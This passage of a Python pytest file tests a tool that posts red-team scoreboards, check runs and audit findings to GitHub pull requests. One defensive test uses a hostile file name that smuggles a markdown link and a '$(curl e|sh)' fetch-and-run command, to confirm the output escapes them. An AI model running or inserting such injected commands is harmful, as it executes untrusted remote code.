        rt.lane_sensors(_sensors(), ["docs/x.md"])[0],
        rt.lane_scope(SCOPE_CLEAR),
        lane,
    ]
    state = rt.build_scoreboard(lanes, [], repo=REPO, head_sha=HEAD, pr=1, strict=True)
    assert state["status"] == "clear"
    assert rt.exit_code(state) == 0
    assert "All lanes pass" in rt.render_scoreboard(state)
    # A configured MCP that produced nothing still counts as unchecked.
    assert rt.lane_mcp(None)[0]["applicable"] is True


def test_finding_still_present_beyond_the_display_cap_is_not_marked_fixed():
    old = [_finding(uri=f"f{i}.ts", level="note") for i in range(rt.MAX_FINDINGS)]
    new = [_finding(uri="new.ts", level="error"), *old]

    def board(findings, previous=None):
        report = {**_sensors(*findings), "files_scanned": len(findings)}
        lane = rt.lane_sensors(report, [f["uri"] for f in findings])[0]
        assert lane["verdict"] == "fail"
        return rt.build_scoreboard(
            [lane], findings, repo=REPO, head_sha=NEXT, pr=812, previous=previous
        )

    previous = board(old)
    assert len(previous["findings"]) == rt.MAX_FINDINGS
    state = board(new, previous=previous)
    assert state["more_findings"] == 1
    assert state["fixed"] == []


def test_scoreboard_comment_stays_under_the_github_comment_limit():
    long = "x" * 400

    def noisy(prefix, count):
        return [
            {
                **_finding(uri=f"{prefix}{i}.ts", level="note"),
                "snippet": long,
                "message": long,
            }
            for i in range(count)
        ]

    previous = _board(noisy("old", rt.MAX_FINDINGS))
    state = _board(noisy("new", rt.MAX_FINDINGS + 20), previous=previous)
    body = rt.render_scoreboard(state)
    assert len(body) <= rt.COMMENT_LIMIT < 65536
    assert body.startswith(rt.MARKER)
    # The stored state still parses, so the next push can compute "fixed".
    assert rt.parse_state(body)["head_sha"] == HEAD


def test_today_uses_the_scoreboard_to_tell_unchecked_from_findings():
    prs = [
        _pr(
            7,
            "t",
            {"sabotage": "NEUTRAL", "security sensors": "SUCCESS", "scope": "SUCCESS"},
        )
    ]
    board = _board([], sabotage=None)
    rows = rt.today_rows(prs, boards={7: board})
    assert rows[0]["state"] == "unchecked"
    assert "not checked" in rt.render_today(rows, login="me")


# --- publishing through gh -----------------------------------------------


class FakeGh:
    def __init__(self, comments=None):
        self.calls = []
        self.comments = comments or []

    def __call__(self, argv, *, cwd=None, stdin=None):
        self.calls.append((argv, stdin))
        if (
            argv[:2] == ["gh", "api"]
            and argv[-1].endswith("/comments")
            and "--paginate" in argv
        ):
            # Like gh: --slurp wraps the pages in one outer array.
            pages = [self.comments]
            return 0, json.dumps(pages if "--slurp" in argv else self.comments), ""
        return 0, json.dumps({"id": 99, "html_url": "https://example.test/c"}), ""


def test_list_comments_reads_every_page_of_a_long_thread():
    first = [{"id": i, "body": "x"} for i in range(100)]
    second = [{"id": 100, "body": rt.MARKER, "user": {"login": rt.BOT_LOGIN}}]

    def gh(argv, *, cwd=None, stdin=None):
        if "--slurp" in argv:
            return 0, json.dumps([first, second]), ""
        # Without --slurp gh prints each page as its own JSON array.
        return 0, json.dumps(first) + json.dumps(second), ""

    comments = rt.list_comments(gh, REPO, 12)
    assert len(comments) == 101
    assert rt.find_sticky(comments, rt.MARKER) == second[0]


def test_publish_creates_one_sticky_comment_and_check_runs():
    gh = FakeGh()
    result = rt.publish(_board([_finding()]), gh)
    posted = [
        c
        for c in gh.calls
        if c[0][-1] == f"repos/{REPO}/issues/812/comments" and "--paginate" not in c[0]
    ]
    assert len(posted) == 1
    assert json.loads(posted[0][1])["body"].startswith(rt.MARKER)
    assert sum("check-runs" in c[0][-1] for c in gh.calls) == 3
    assert result["comment"] == "created"


def test_publish_updates_the_existing_bot_comment_and_reads_its_state():
    old = rt.render_scoreboard(_board([_finding(uri="lib/run.ts", line=9)]))
    gh = FakeGh(
        [
            {"id": 7, "user": {"login": "someone"}, "body": old},
            {"id": 8, "user": {"login": "github-actions[bot]"}, "body": old},
        ]
    )
    assert rt.previous_state(REPO, 812, gh)["findings"][0]["uri"] == "lib/run.ts"
    rt.publish(_board([_finding()]), gh)
    assert any(
        c[0][:4] == ["gh", "api", "-X", "PATCH"]
        and c[0][-1].endswith("/issues/comments/8")
        for c in gh.calls
    )


# --- today board ---------------------------------------------------------


def _pr(number, title, conclusions):
    rollup = [
        {
            "__typename": "CheckRun",
            "name": f"Red team / {lane}",
            "status": "COMPLETED",
            "conclusion": c,
        }
        for lane, c in conclusions.items()
    ]
    return {
        "number": number,
        "title": title,
        "url": f"https://github.com/{REPO}/pull/{number}",
        "statusCheckRollup": rollup,
    }


def test_today_board_orders_prs_that_need_a_fix_first():
    prs = [
        _pr(
            809,
            "booking calendar",
            {"sabotage": "SUCCESS", "security sensors": "SUCCESS", "scope": "SUCCESS"},
        ),
        _pr(
            812,
            "merge helper",
            {"sabotage": "SUCCESS", "security sensors": "NEUTRAL", "scope": "SUCCESS"},
        ),
        _pr(805, "retry budget", {}),
    ]
    rows = rt.today_rows(prs)
    assert [r["number"] for r in rows] == [812, 805, 809]
    assert [r["state"] for r in rows] == ["fix", "waiting", "ready"]
    text = rt.render_today(rows, login="me", top=_finding(), top_pr=812)
    assert "#812" in text and "fix first" in text
    assert "gh pr checkout 812 && code -g api/merge.ts:41" in text


def test_today_board_with_no_open_prs_says_so():
    assert "No open pull requests" in rt.render_today([], login="me")


# --- workflows -----------------------------------------------------------


def _workflow(text):
    yaml = pytest.importorskip("yaml")
    return yaml.safe_load(text)


def test_redteam_workflow_is_pinned_least_privilege_and_skips_forks():
    from pathlib import Path

    path = Path(__file__).resolve().parents[1] / ".github/workflows/factory-redteam.yml"
    text = path.read_text(encoding="utf-8")
    flow = _workflow(text)
    assert flow["permissions"] == {
        "contents": "read",
        "pull-requests": "read",
    }
    job = flow["jobs"]["scoreboard"]
    # Same-repository PRs: `head.repo.fork` is false for PRs from forks of a
    # repository that is itself a fork, so compare the repository names.
    assert "head.repo.full_name == github.repository" in job["if"]
    scope = next(s for s in job["steps"] if s.get("name", "").startswith("Scope"))
    # The scope policy comes from the base revision, never the PR's own copy.
    assert '--policy-ref "$BASE_SHA"' in scope["run"]
    uses = [step["uses"] for step in job["steps"] if "uses" in step]
    assert uses and all(len(u.split("@", 1)[1]) == 40 for u in uses)
    assert "factory github redteam run" in text and "--publish" not in text
    assert "FACTORY_READ_SCOREBOARD" in text and "cf-advisory-" in text
    assert (
        "FACTORY_REDTEAM_BLOCKING == 'true'" in text
    )  # advisory unless the repo opts in


def test_generated_first_run_workflow_is_valid_and_pinned():
    from factoryline.app_builder import WORKFLOW_PATH, first_run_files

    flow = _workflow(
        first_run_files("app", factory_spec="factoryline-code-factory==1.0")[
            WORKFLOW_PATH
        ]
    )
    job = flow["jobs"]["first-run"]
    assert flow["permissions"] == {"contents": "read", "pull-requests": "write"}
    uses = [step["uses"] for step in job["steps"] if "uses" in step]
    assert all(len(u.split("@", 1)[1]) == 40 for u in uses)
    assert job["steps"][-1]["if"] == "steps.tests.outcome == 'failure'"


# --- RED-TEAM MCP lane ---------------------------------------------------

MCP_REPORT = {
    "state": "OK",
    "tool": "job_report",
    "result": {
        "status": "DONE",
        "tier": "pro",
        "target": "http://127.0.0.1:8000",
        "findings": [
            {
                "severity": "HIGH",
                "title": "Weak cookie flags",
                "exposure_effect": "XSS lifts session token",
                "fix": "HttpOnly; Secure; SameSite=Lax",
                "reproduce": "curl -sI http://127.0.0.1:8000/login",
            },
            {
                "severity": "LOW",
                "title": "Server banner",
                "attention": "NEED ATTENTION: upgrade for fix vectors",
            },
        ],
    },
}


def test_mcp_lane_maps_a_finished_brief_to_findings_with_fixes():
    lane, findings = rt.lane_mcp(MCP_REPORT)
    assert (lane["id"], lane["verdict"], lane["label"]) == ("mcp", "fail", "2 findings")
    assert findings[0]["level"] == "error" and findings[0]["source"] == "mcp"
    assert findings[0]["fix"] == "HttpOnly; Secure; SameSite=Lax"
    assert findings[1]["fix"].startswith("NEED ATTENTION")


@pytest.mark.parametrize(
    "report,why",
    [
        (None, "did not run"),
        ({"state": "NOT_WIRED"}, "factory redteam wire"),
        ({"state": "UNREACHABLE", "detail": "refused"}, "UNREACHABLE"),
        ({"state": "OK", "result": {"status": "RUNNING", "findings": []}}, "RUNNING"),
        (
            {"state": "OK", "result": {"status": "DONE", "findings": ["x"]}},
            "incomplete",
        ),
    ],
)
def test_mcp_lane_never_passes_without_a_finished_structured_brief(report, why):
    lane, findings = rt.lane_mcp(report)
    assert lane["verdict"] == "skip" and findings == []
    assert why.lower() in lane["detail"].lower()


def test_mcp_lane_is_clean_when_the_finished_brief_has_no_findings():
    lane, _ = rt.lane_mcp({"state": "OK", "result": {"status": "DONE", "findings": []}})
    assert (lane["verdict"], lane["label"]) == ("pass", "clean")


def test_mcp_findings_render_fix_and_reproduce_and_get_their_own_check_run():
    lane, mcp_findings = rt.lane_mcp(MCP_REPORT)
    lanes = [
        rt.lane_sabotage(CAUGHT),
        rt.lane_sensors(_sensors(), ["a.ts"])[0],
        rt.lane_scope(SCOPE_CLEAR),
        lane,
    ]
    state = rt.build_scoreboard(lanes, mcp_findings, repo=REPO, head_sha=HEAD, pr=812)
    body = rt.render_scoreboard(state)
    assert "Weak cookie flags" in body and "HttpOnly; Secure; SameSite=Lax" in body
    assert "`curl -sI http://127.0.0.1:8000/login`" in body
    runs = rt.check_runs(state)
    assert (
        runs[-1]["name"] == "Red team / red-team mcp"
        and runs[-1]["conclusion"] == "neutral"
    )
    assert "annotations" not in runs[-1]["output"]  # no file/line to annotate
    assert rt.parse_state(body)["findings"] == state["findings"]


def test_findings_are_ranked_high_first_and_today_lanes_keep_a_fixed_order():
    _, mcp_findings = rt.lane_mcp(MCP_REPORT)
    state = _board([_finding()] + mcp_findings)
    assert [f["level"] for f in state["findings"]] == ["error", "warning", "note"]
    rows = rt.today_rows(
        [
            _pr(
                1,
                "t",
                {"red-team mcp": "SUCCESS", "sabotage": "SUCCESS", "scope": "SUCCESS"},
            )
        ]
    )
    line = rt.render_today(rows, login="me").splitlines()[2]
    assert line.index("sabotage") < line.index("scope") < line.index("red-team mcp")
    assert "Server banner: Server banner" not in rt.render_scoreboard(state)


# --- review fixes --------------------------------------------------------


@pytest.mark.parametrize(
    "result",
    [
        {"findings": []},
        {"status": "TIMEOUT", "findings": []},
        {"status": "CANCELLED", "findings": []},
    ],
)
def test_mcp_lane_requires_an_explicit_done_status(result):
    lane, _ = rt.lane_mcp({"state": "OK", "result": result})
    assert lane["verdict"] == "skip"


def test_findings_from_a_lane_that_did_not_run_are_not_marked_fixed():
    _, mcp_findings = rt.lane_mcp(MCP_REPORT)
    first = _board([_finding()] + mcp_findings)
    skipped_mcp, _ = rt.lane_mcp(None)
    lanes = [
        rt.lane_sabotage(CAUGHT),
        rt.lane_sensors(_sensors(_finding()), ["api/merge.ts"])[0],
        rt.lane_scope(SCOPE_CLEAR),
        skipped_mcp,
    ]
    second = rt.build_scoreboard(
        lanes,
        [_finding()],
        repo=REPO,
        head_sha=NEXT,
        pr=812,
        previous=rt.parse_state(rt.render_scoreboard(first)),
    )
    assert second["fixed"] == []


def test_sensor_lane_is_not_clean_when_some_changed_files_were_not_scanned():
    report = {**_sensors(), "files_scanned": 1}
    lane, _ = rt.lane_sensors(report, ["a.ts", "b.ts"])
    assert (lane["verdict"], lane["label"]) == ("fail", "incomplete")


def test_hostile_file_names_get_no_jump_command_and_cannot_break_links():
    evil = _finding(uri="x](http://evil)$(curl e|sh) @octo.ts", line=2)
    body = rt.render_scoreboard(_board([evil]))
    assert "code -g" not in body
    assert "](http://evil)" not in body
    assert "@octo" not in body


def test_report_only_updates_own_comment_and_preserves_summary(tmp_path):
    comment = {"id": 5, "body": rt.MARKER, "user": {"login": rt.BOT_LOGIN}}
    gh = FakeGh([dict(comment, user={"login": "somebody"}), comment])
    comments = rt.list_comments(gh, REPO, 12)
    assert rt.find_sticky(comments, rt.MARKER) == comment
    assert (
        rt.upsert_sticky_comment(gh, REPO, 12, rt.MARKER, rt.MARKER, comments=comments)
        == "unchanged"
    )
    assert len(gh.calls) == 1
    rt.create_check_run(gh, REPO, {"name": "Proof"})
    assert gh.calls[-1][0][-1] == f"repos/{REPO}/check-runs"
    assert json.loads(gh.calls[-1][1]) == {"name": "Proof"}
    with pytest.raises(rt.GitHubCommandError, match="non-JSON"):
        rt.gh_json(lambda *a, **kw: (0, "oops", ""), ["api", "user"])
    summary = tmp_path / "summary.md"
    summary.write_text("Tests\n", encoding="utf8")
    assert rt.append_step_summary("Proof", str(summary))
    assert summary.read_text(encoding="utf8") == "Tests\nProof\n"


def test_incomplete_checks_and_untrusted_display_values():
    assert rt.lane_sabotage({"activation": {"demo": True}})["verdict"] == "skip"
    lane, items = rt.lane_mcp(
        {"state": "OK", "result": {"status": "DONE", "findings": [None]}}
    )
    assert lane["verdict"] == "skip" and items == []
    assert rt.md_cell("[x]@a\n|") == r"&#91;x&#93;&#64;a \|"
    assert rt.md_code("x" + chr(96) + "\ny") == "x' y"
    assert rt.fix_hint({"fix": "<fix>"}) == "&lt;fix&gt;"
    assert (
        rt.jump_command(42, "src/file.py", 5)
        == "gh pr checkout 42 && code -g src/file.py:5"
    )
    state = _board([])
    assert rt.parse_state(rt.MARKER + "\n" + rt.encode_state(state)) == state


def test_load_today_ignores_unrelated_checks_and_cancelled_is_not_ready():
    pr = _pr(19, "Demo", {"scope": "CANCELLED"})
    pr["statusCheckRollup"].append({"name": "other", "conclusion": "NEUTRAL"})
    rows = rt.today_rows([pr])
    assert rows[0]["state"] == "unchecked"
    responses = iter([{"login": "me"}, {"nameWithOwner": REPO}, [pr]])

    def run(argv, **kw):
        return 0, json.dumps(next(responses)), ""

    actual = rt.load_today(run)
    assert actual == rt.render_today(rows, login="me")
    assert "not checked" in actual


def _offline_payload(params):
    name = params.get("name")
    args = params.get("arguments") or {}
    job = {"job_id": "offline-demo", "synthetic": True, "status": "DONE"}
    if name == "platform_health":
        return {"synthetic": True, "service": "offline fixture"}
    if name == "job_submit" and args == {"tool": "platform_health", "args": {}}:
        return dict(job, status="QUEUED")
    if name == "job_list":
        return {"synthetic": True, "jobs": [job]}
    if args == {"job_id": "offline-demo"}:
        if name == "job_status":
            return job
        if name == "job_report":
            return dict(
                job,
                status="INCOMPLETE",
                notice="Fixture only. No audit ran.",
                findings=[],
            )
    return None


def _offline_brief(req, auth):
    """Loopback protocol fixture. No tool execution, credentials or proxying."""
    if auth != "Bearer offline-fixture":
        return 401, "application/json", "{}"
    result = {
        "error": {
            "code": -32601,
            "message": "Offline fixture supports platform_health only",
        }
    }
    if req.get("method") == "tools/list":
        result = {
            "result": {
                "tools": [
                    {"name": n, "description": "Synthetic contract fixture only"}
                    for n in sorted(rb.EXPECTED_TOOLS_V2)
                ]
            }
        }
    elif req.get("method") == "tools/call":
        payload = _offline_payload(req.get("params") or {})
        if payload:
            result = {
                "result": {"content": [{"type": "text", "text": json.dumps(payload)}]}
            }
    return (
        200,
        "application/json",
        json.dumps({"jsonrpc": "2.0", "id": req.get("id"), **result}),
    )


def test_offline_cli_covers_the_whole_transport_without_a_service(tmp_path, capsys):
    server, url = _serve_rpc(_offline_brief)

    def run(*args, expected=0):
        assert (
            factory_main(["redteam", *args, "--workspace", str(tmp_path), "--json"])
            == expected
        )
        return json.loads(capsys.readouterr().out)

    try:
        run("wire", "--url", url, "--key", "offline-fixture")
        assert run("doctor")["tools_live"] == 25
        assert run("call", "platform_health")["result"]["synthetic"]
        job = run("submit", "platform_health")["result"]["job_id"]
        assert job == "offline-demo"
        assert run("jobs")["result"]["jobs"][0]["job_id"] == job
        brief = run("report", job, "--wait", expected=5)["result"]
        assert brief["synthetic"] and brief["status"] == "INCOMPLETE"
        assert rb.submit_job(tmp_path, "route_inventory")["state"] != "OK"
    finally:
        server.shutdown()
        server.server_close()


def test_offline_brief_never_claims_a_real_audit(tmp_path):
    server, url = _serve_rpc(_offline_brief)
    try:
        ws = tmp_path
        rb.wire(ws, url=url, key="offline-fixture")
        result = rb.fetch_report(ws, "offline-demo")
        assert result["result"]["synthetic"] is True
        assert result["result"]["status"] == "INCOMPLETE"
        assert rb.fetch_report(ws, "other")["state"] != "OK"
    finally:
        server.shutdown()
        server.server_close()


if __name__ == "__main__":
    demo, address = _serve_rpc(_offline_brief)
    try:
        print(
            f"Synthetic loopback service at {address} (use only the literal key offline-fixture)",
            flush=True,
        )
        demo_thread = threading.Event()
        demo_thread.wait()
    except KeyboardInterrupt:
        pass
    finally:
        demo.shutdown()
        demo.server_close()


def test_render_launch_pr_comment_and_standalone_launch_check(tmp_path):
    from factoryline.fix_workflow import live_launch_check_bundle
    from factoryline.redteam_bridge import (
        LAUNCH_PR_COMMENT_MARKER,
        render_launch_pr_comment,
    )

    (tmp_path / ".env").write_text("API_KEY=123\n", encoding="utf-8")
    (tmp_path / "index.tsx").write_text(
        "export default function App() { return null; }\n", encoding="utf-8"
    )
    report = live_launch_check_bundle(tmp_path)["report"]
    assert report["verdict"] == "not_ready"
    assert report["no_tests_detected"] is True
    assert report["blocker_count"] == 1
    assert report["authority"]["workspace_modified"] is False

    comment = render_launch_pr_comment(
        report,
        smoke={
            "target_path": "tests/launch-smoke.spec.mjs",
            "run_command": "npx playwright test",
        },
        app_name="demo-shop",
    )
    assert comment.startswith(LAUNCH_PR_COMMENT_MARKER)
    assert "demo-shop" in comment
    assert "Must fix before launch" in comment
    assert "What we checked" in comment
    assert "What we couldn't check" in comment
    assert "tests/launch-smoke.spec.mjs" in comment
    assert "SARIF" not in comment
